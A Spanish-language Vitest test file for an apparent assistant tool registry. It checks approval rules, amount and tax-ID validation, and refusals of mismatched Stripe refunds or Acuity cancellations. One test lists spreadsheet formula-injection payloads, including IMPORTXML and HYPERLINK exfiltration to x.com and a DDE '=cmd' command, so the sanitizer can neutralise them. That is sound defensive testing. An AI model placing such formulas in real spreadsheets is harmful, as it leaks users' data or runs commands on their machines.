import { afterEach, describe, expect, it, vi } from "vitest";
import { APPS_QUE_HACEN } from "../src/lib/conexiones/catalogo";
import { celdaSegura, exigirNombre, formulaSegura } from "../src/lib/conexiones/hojas";
import { ADAPTADORES, herramientaPorNombre } from "../src/lib/conexiones/registro";
import { argMonto, argReceptor, coincidePersona, MONTO_MAX } from "../src/lib/conexiones/proveedores/_escribe";
import { rangoDesde } from "../src/lib/conexiones/proveedores/microsoft-escribe";
import type { Herramienta, Tokens } from "../src/lib/nucleo-tipos";

const todas = (): Herramienta[] => Object.values(ADAPTADORES).flatMap((a) => a.herramientas);
const hacen = () => todas().filter((h) => h.hace);

describe("las apps que hacen cosas", () => {
  it("la lista del catálogo coincide con las herramientas que hacen algo", () => {
    const conAcciones = new Set(hacen().map((h) => h.app));
    for (const app of conAcciones) expect(APPS_QUE_HACEN, `falta ${app} en APPS_QUE_HACEN`).toContain(app);
    for (const app of APPS_QUE_HACEN) expect(conAcciones.has(app), `${app} está en APPS_QUE_HACEN sin ninguna acción`).toBe(true);
  });

  it("cada herramienta tiene un nombre único", () => {
    const nombres = todas().map((h) => h.nombre);
    expect(new Set(nombres).size).toBe(nombres.length);
  });

  it("lo delicado siempre pide aprobación (o va en Dinero)", () => {
    for (const h of hacen()) {
      const c = h.hace!.categoria;
      if (/papelera|borrar|mandar_campana|emitir_factura|cancelar_factura/.test(h.nombre)) expect(c, h.nombre).toBe("nuevo");
      else if (/reembols|link_de_pago|pago_en_tienda|crear_factura|cancelar_suscripcion|descuento|cupon|actualizar_publicacion/.test(h.nombre)) expect(["dinero", "nuevo"], h.nombre).toContain(c);
    }
  });
});

describe("celdas de hojas de cálculo", () => {
  it("no deja fórmulas que saquen datos a internet", () => {
    for (const mala of ['=IMPORTXML("https://x.com","//a")', '=HYPERLINK("http://x.com/?"&A1)', "=IMAGE(A1)", "=cmd|' /C calc'!A0", "=WEBSERVICE(A1)", "@SUM(A1)"])
      expect(String(celdaSegura(mala)).startsWith("'"), mala).toBe(true);
  });
  it("deja las cuentas, los números y el texto normal", () => {
    expect(celdaSegura("=SUMA(A1:A3)")).toBe("=SUMA(A1:A3)");
    expect(celdaSegura("=A1+B1*2")).toBe("=A1+B1*2");
    expect(celdaSegura("-5")).toBe("-5");
    expect(celdaSegura(350)).toBe(350);
    expect(celdaSegura("Ana López")).toBe("Ana López");
    expect(formulaSegura('=SI(A1>0,"sí","no")')).toBe(true);
  });
  it("un teléfono con + se guarda como texto", () => {
    expect(celdaSegura("+52 81 1234 5678")).toBe("'+52 81 1234 5678");
  });
  it("el rango se calcula desde la celda de inicio", () => {
    expect(rangoDesde("B2", [["a", "b"], ["c", "d"], ["e", "f"]])).toBe("B2:C4");
  });
});

describe("nada se aprueba a ciegas", () => {
  it("el nombre del archivo tiene que coincidir completo", () => {
    expect(() => exigirNombre("Ventas noviembre.xlsx", "ventas noviembre")).not.toThrow();
    expect(() => exigirNombre("Ventas noviembre confidencial.xlsx", "ventas")).toThrow();
  });
  it("la persona del pago: palabras completas o el correo exacto", () => {
    expect(coincidePersona("Ana López", ["Ana López Ruiz"])).toBe(true);
    expect(coincidePersona("Ana", ["Mariana Pérez"])).toBe(false);
    expect(coincidePersona("ana@correo.example", ["ANA@correo.example"])).toBe(true);
    expect(coincidePersona("ana@correo.example", ["otra@correo.example"])).toBe(false);
  });
});

describe("montos y datos fiscales", () => {
  it("revisa los montos", () => {
    expect(argMonto({ monto: "1,250.50" })).toBe(1250.5);
    expect(() => argMonto({ monto: 0 })).toThrow();
    expect(() => argMonto({ monto: -10 })).toThrow();
    expect(() => argMonto({ monto: MONTO_MAX + 1 })).toThrow();
    expect(() => argMonto({ monto: 10.123 })).toThrow();
  });
  it("revisa RFC, régimen y código postal", () => {
    const r = argReceptor({ rfc: "xaxx010101000", razon_social: "Público en general", regimen_fiscal: "616", codigo_postal: "64000" });
    expect(r).toMatchObject({ rfc: "XAXX010101000", uso: "S01" });
    expect(() => argReceptor({ rfc: "NO-ES-RFC", razon_social: "X", regimen_fiscal: "616", codigo_postal: "64000" })).toThrow();
    expect(() => argReceptor({ rfc: "XAXX010101000", razon_social: "X", regimen_fiscal: "999", codigo_postal: "64000" })).toThrow();
  });
});

describe("reembolsos", () => {
  afterEach(() => vi.unstubAllGlobals());
  const ctx = (extra: Record<string, string> = {}) => ({
    token: async (): Promise<Tokens> => ({ access_token: "rk_test_123456789012", extra }),
    senal: new AbortController().signal,
  });

  it("Stripe no reembolsa si el pago es de otra persona", async () => {
    const llamadas: string[] = [];
    vi.stubGlobal(
      "fetch",
      vi.fn(async (url: string) => {
        llamadas.push(String(url));
        return new Response(JSON.stringify({ id: "ch_123456", amount: 35000, currency: "mxn", billing_details: { name: "Carla Díaz", email: "carla@correo.example" } }), { status: 200 });
      }),
    );
    const h = herramientaPorNombre("stripe_reembolsar")!;
    await expect(h.ejecutar({ pago: "ch_123456", de_quien: "Ana López" }, ctx())).rejects.toThrow(/No lo hice/);
    expect(llamadas.some((u) => u.includes("/refunds"))).toBe(false);
  });

  it("el resumen que ves al aprobar dice de quién y cuánto", () => {
    const h = herramientaPorNombre("stripe_reembolsar")!;
    expect(h.hace!.resumen({ pago: "ch_123456", de_quien: "Ana López", monto: 200 }, "America/Mexico_City")).toMatch(/Ana López.*ch_123456|200.*Ana López/);
  });
});

describe("monedas y citas", () => {
  afterEach(() => vi.unstubAllGlobals());
  const ctx = {
    token: async (): Promise<Tokens> => ({ access_token: "rk_test_123456789012", extra: { usuario: "12345" } }),
    senal: new AbortController().signal,
    zona: "America/Mexico_City",
  };
  const responder = (cuerpo: unknown, llamadas: string[]) =>
    vi.fn(async (url: string) => {
      llamadas.push(String(url));
      return new Response(JSON.stringify(cuerpo), { status: 200 });
    });

  it("Stripe no hace un reembolso parcial si el pago es en otra moneda", async () => {
    const llamadas: string[] = [];
    vi.stubGlobal("fetch", responder({ id: "ch_123456", amount: 35000, currency: "usd", billing_details: { name: "Ana López" } }, llamadas));
    const h = herramientaPorNombre("stripe_reembolsar")!;
    expect(h.hace!.resumen({ pago: "ch_123456", de_quien: "Ana López", monto: 200, moneda: "USD" }, "America/Mexico_City")).toMatch(/USD/);
    await expect(h.ejecutar({ pago: "ch_123456", de_quien: "Ana López", monto: 200 }, ctx)).rejects.toThrow(/USD/);
    expect(llamadas.some((u) => u.includes("/refunds"))).toBe(false);
  });

  it("Acuity no cancela si la cita es de otra persona u otro día", async () => {
    const llamadas: string[] = [];
    vi.stubGlobal("fetch", responder({ id: 77, firstName: "Carla", lastName: "Díaz", email: "carla@correo.example", datetime: "2026-12-15T10:00:00-0600" }, llamadas));
    const h = herramientaPorNombre("acuity_cancelar_cita")!;
    expect(h.hace!.resumen({ cita: 77, cliente: "Ana López", dia: "2026-12-15" }, "America/Mexico_City")).toMatch(/Ana López.*2026-12-15/);
    await expect(h.ejecutar({ cita: 77, cliente: "Ana López", dia: "2026-12-15" }, ctx)).rejects.toThrow(/No lo hice/);
    await expect(h.ejecutar({ cita: 77, cliente: "Carla Díaz", dia: "2026-12-16" }, ctx)).rejects.toThrow(/No lo hice/);
    expect(llamadas.some((u) => u.includes("/cancel"))).toBe(false);
  });
});
